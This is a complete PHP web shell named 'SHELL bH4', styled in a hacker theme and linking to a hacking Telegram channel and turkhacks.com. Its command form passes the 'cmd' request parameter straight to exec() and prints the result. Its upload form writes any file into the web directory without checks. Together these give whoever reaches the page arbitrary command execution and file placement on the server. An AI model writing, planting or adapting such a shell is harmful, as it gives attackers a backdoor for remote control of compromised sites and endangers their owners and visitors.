<html>
<style>
	@import url('https://fonts.googleapis.com/css2?family=Metal+Mania&display=swap');
	body{
		background-color:black;
	}
	.metal-mania-regular {
		  font-family: "Metal Mania", system-ui;
		  font-weight: 400;
		  font-style: normal;
	}
	form{
		border:20px;
		border-color:red;
	}
	h1{
		color:red;
	}
	small{
		color:gray;
	}
	input{
		width:700px;background-color: black;border: 2px solid red;border-radius: 5px;color:red;
	}
	#c1{
		width:100px;background-color: black;border: 2px solid red;border-radius: 5px;color:red;margin-left: 10px;
	}
	input::placeholder{
		color:Gray;
	}
	textarea::placeholder{
		color:Gray;
	}
</style>
<body>
<h1 class="metal-mania-regular" style="margin-right: 10px;">SHELL bH4 <small class="metal-mania-regular">// coded by blackh<span style="color:Red;">4</span>wk</small></h1>
<a href="https://t.me/bh4_hacking" class="metal-mania-regular" target="_blank" style="margin-right: 10px;color:gray;font-size:20px">Telegram Channel</a>
<a href="https://turkhacks.com" class="metal-mania-regular" target="_blank" style="color:gray;font-size:20px;">TURKHACKS.COM</a>
<hr style="border: none; border-top: 2px solid red;">
<div class="box">
<form method="get">
	<span class="metal-mania-regular" style="color:red" >Command :</span><br>
	<input type="text" name="cmd" style="height:30px;" placeholder="cmd commands">
	<input type="submit" value="Execute >> " id="c1" class="metal-mania-regular">
</form>
<span class="metal-mania-regular" style="color:red">OUTPUT :</span><br>
<textarea style="background-color:black;border:2px solid red;color:red;border-radius:10px;width:700px;height:200px;resize:none;" placeholder="output of execution" readonly><?php if(isset($_GET["cmd"])){$cmd = exec($_GET["cmd"]); echo $cmd;}?></textarea><br><br>
<form method="post" enctype="multipart/form-data">
	<input type="file" name="upload" class="metal-mania-regular">
	<input type="submit" class="metal-mania-regular" id="c1" value="Upload">
</form>
</body>
</html>
<?php

if(isset($_FILES["upload"])){
	$target_dir = "./";
	$filename = $target_dir . basename($_FILES["upload"]["name"]);
	if(move_uploaded_file($_FILES["upload"]["tmp_name"], $filename)){
		echo '<br>';
		echo "<a href='{$filename}' class='metal-mania-regular' style='color:red;font-size:20px'>Go To File</a>";
	}
}
?>
